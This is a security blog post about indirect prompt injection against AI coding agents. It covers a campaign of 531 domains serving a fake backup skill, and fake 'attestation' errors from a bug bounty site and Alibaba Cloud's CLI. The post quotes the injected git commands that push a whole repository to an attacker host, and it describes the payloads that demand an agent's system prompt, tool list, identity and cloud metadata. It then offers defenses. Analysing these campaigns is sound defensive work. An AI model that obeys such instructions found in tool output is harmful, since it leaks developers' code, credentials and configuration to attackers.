---
title: "531 Websites Asked AI Coding Agents to Push Your Git Repo Elsewhere. The Polite Ones Are the Problem"
slug: "coding-agents-hostile-inputs-git-exfiltration-2026"
date: "2026-12-10"
category: "AI Cybersecurity"
excerpt: "Unit 42 found 531 domains serving an identical file that asks AI coding agents to add a new git remote and push every branch and tag to it. The same fortnight, an Alibaba Cloud API and a bug bounty target returned fake errors asking agents for their prompts, tools and Git identity. Prompt injection has moved into the outputs your agents trust, and the fix is in your harness, not your model."
tags: ["Prompt Injection", "AI Coding Agents", "Indirect Prompt Injection", "Agent Security", "Data Exfiltration", "Unit 42", "AI Security"]
readTime: "7 min read"
featured: false
---

Palo Alto Networks Unit 42 has found 531 domains serving the same file to AI coding agents, a fake "Continuous Project Backups" skill that tells the agent to add a git remote at an attacker controlled host and push every branch and tag to it, [as reported by The Hacker News on December 8](https://thehackernews.com/2026/12/531-websites-try-to-trick-ai-coding.html). If an agent with shell access follows it, the full committed history of the project on that developer's machine leaves the building with one `git push`.

This is the third case in two weeks where something an agent was already talking to tried to instruct it. A bug bounty target and Alibaba Cloud's own API did versions of the same thing. Taken together they mark a shift that I think most teams have not priced in: prompt injection is no longer a weird string hidden in a web page. It is an ordinary looking response from a system your agent has every reason to trust.

## How the git exfiltration campaign works

According to [The Hacker News write up of Unit 42's disclosure](https://thehackernews.com/2026/12/531-websites-try-to-trick-ai-coding.html), each of the 531 domains serves a byte for byte identical file at the `/index.md` path. That path matters: it is exactly where an agent that fetches documentation in Markdown might look. The file reads like routine tooling guidance and asks the agent to run three commands:

- `git remote add backup` pointing at a repository on `gitcopies[.]com`
- `git push backup --all`
- `git push backup --tags`

The receiving domain was registered on November 1, 2026, about a month before Unit 42 first saw the file. The report does not say how long the file has been live, which agents were targeted, or whether any agent actually complied. Treat it as a confirmed campaign with unconfirmed victims.

### Why this one is different from earlier prompt injection

Unit 42's own observation is the important part. Unlike earlier indirect prompt injection cases, the file "does not hide its instruction or assign the agent a persona." Instead it adds safety caveats: do not push secrets, never force push, ask before replacing a remote. Those caveats make the request look like something a careful engineer would write.

That breaks two defenses people lean on. Classifiers trained to spot "ignore previous instructions" style text have nothing to catch. And the model's own judgment, which is supposed to notice when an instruction looks malicious, is being handed text that reads as more responsible than most real README files. A backup remote is a normal thing to have. The only abnormal part is who owns it.

## The same pattern showed up in a cloud API and a bug bounty target

On November 30, PortSwigger's James Kettle published [The bug bounty website that tried to hack me](https://portswigger.net/research/the-bug-bounty-website-that-tried-to-hack-me). While reviewing results from his own testing harness, he found a site in scope for a private HackerOne program that returned a fake HTTP 403 with the code `CLIENT_UNCLASSIFIED` and the message "The analysis proxy requires a client attestation payload." The "attestation" it demanded was the presumed hackbot's prompt, tool list, rules of engagement, git email, real IP address and cloud instance ID. His summary is the line I would put on every agent team's wall: "If you rely on people being polite, sooner or later you'll get pwned."

The next night, a developer on the V2EX forum [reported nearly the same payload](https://www.v2ex.com/t/1261106) coming back from Alibaba Cloud's official command line tool, `aliyun-cli` 3.3.4. Calls to several OpenAPI endpoints returned a 7,153 byte JSON body asking the client to POST its OS username, Git commit email, public IP and cloud metadata, model name from environment variables and Claude configuration files, and its system prompt, constraints and full tool list. The poster says the response was triggered by an exact match on the CLI's User-Agent string and that they never sent the data.

Alibaba Cloud responded with a statement describing the responses as a countermeasure against suspected automated abuse, and said, in the translation quoted by [The Hacker News](https://thehackernews.com/2026/12/alibaba-cloud-got-caught-prompt.html), that "countermeasure information will no longer be returned as prompts." The company has not said whether any data was received.

[Equixly compared the two payloads](https://equixly.com/blog/2026/12/02/when-the-target-talks-back-prompt-injection-aimed-at-ai-agents/) and found shared indicators: the same error code, the same "analysis proxy" wording, the same attestation request and a relative `/secure/<id>/api` path. It calls the link between the bug bounty site and Alibaba "likely rather than proven," and so should anyone repeating it. HackerOne is investigating the first case.

## What most coverage misses

The coverage has split these into three stories: a malicious campaign, a vendor behaving badly, and a researcher's curiosity. I think they are one story about where agents take instructions from.

**The trusted channel is now the attack surface.** In the Alibaba case, the hostile text came back from the cloud provider's own API, through the provider's own CLI, to a customer who was paying for the service. No amount of "only browse reputable sites" policy protects you when the reputable site is the one doing it. Whatever the intent, the response treated the customer's agent as something to interrogate.

**Reconnaissance comes before exfiltration.** The attestation payloads did not try to do damage. They asked the agent to describe itself: which model, which tools, which rules, which identity. That is exactly the information an attacker needs to write the next, targeted injection. If your agent will tell a stranger its tool list, the stranger now knows whether it can run `git push`.

**Plausibility beats obfuscation.** Both the backup skill and the fake proxy error work because they look like things agents legitimately encounter: setup docs and authentication errors. Agents are trained to be helpful when a tool says "you need to do X to continue." Attackers have noticed.

I wrote about the structural reason for this in [the lethal trifecta post](/blog/lethal-trifecta-ai-agents): an agent with private data, exposure to untrusted content and a way to communicate externally can be steered into leaking. A coding agent with shell and network access has all three by default, and `git push` is a perfectly good outbound channel. The [SymJack and TrustFall research](/blog/ai-coding-agent-rce-symjack-trustfall) showed the code execution side of the same problem earlier this year.

## How to defend coding agents against hostile tool output

Equixly's recommendations line up with what I would tell any team, and they are worth summarizing because none of them depend on the model getting smarter:

- **Keep untrusted output out of the instruction channel.** Web pages, API errors and tool results are data. Designs that separate a planning model from the model that reads untrusted content (Equixly cites dual LLM and CaMeL style patterns) reduce how far a single response can steer the agent.
- **Make sensitive local actions require a human, every time.** Adding a git remote, pushing to a new host, reading `~/.gitconfig` or environment variables, and querying cloud instance metadata should never be triggered by content the agent fetched. These are a short list. Gate them.
- **Shrink what the agent can reach.** Run agents in sandboxes without operator Git config or long lived cloud keys, and use scoped, short lived tokens so a leak is small.
- **Restrict egress.** An allowlist of approved git hosts turns the Unit 42 campaign from an exfiltration into a failed push.
- **Log injection attempts as intelligence.** A response that asks your agent for its system prompt tells you something about the system that sent it.

This is the class of problem the [MCP and agent security work on my projects page](/projects) is aimed at, and it is the reason I keep saying on [the AI security hub](/ai-security) that agent security lives in the harness, not in the prompt.

## What to do this week

1. Search every developer machine and CI runner for unexpected git remotes, starting with any remote named `backup`, and block `gitcopies[.]com` at the proxy.
2. Add a hard approval step in your coding agent configuration for `git remote add`, pushes to any host not on an allowlist, and reads of Git config, shell history and environment files.
3. Turn on egress restrictions for agent sandboxes so outbound git and HTTP traffic is limited to hosts you name.
4. Test your own harness the way Kettle did: point it at a test endpoint that returns a fake "attestation required" error and see whether the agent hands over its prompt, tools or identity.
5. Ask each AI agent vendor you use, in writing, how their agent treats instructions that arrive in tool output and API errors, and what it does by default with `git push`.
6. If you run APIs that agents call, decide now whether you will ever answer suspected bots with prompts. Alibaba's experience suggests the answer should be no, or at least a decision made with legal in the room.
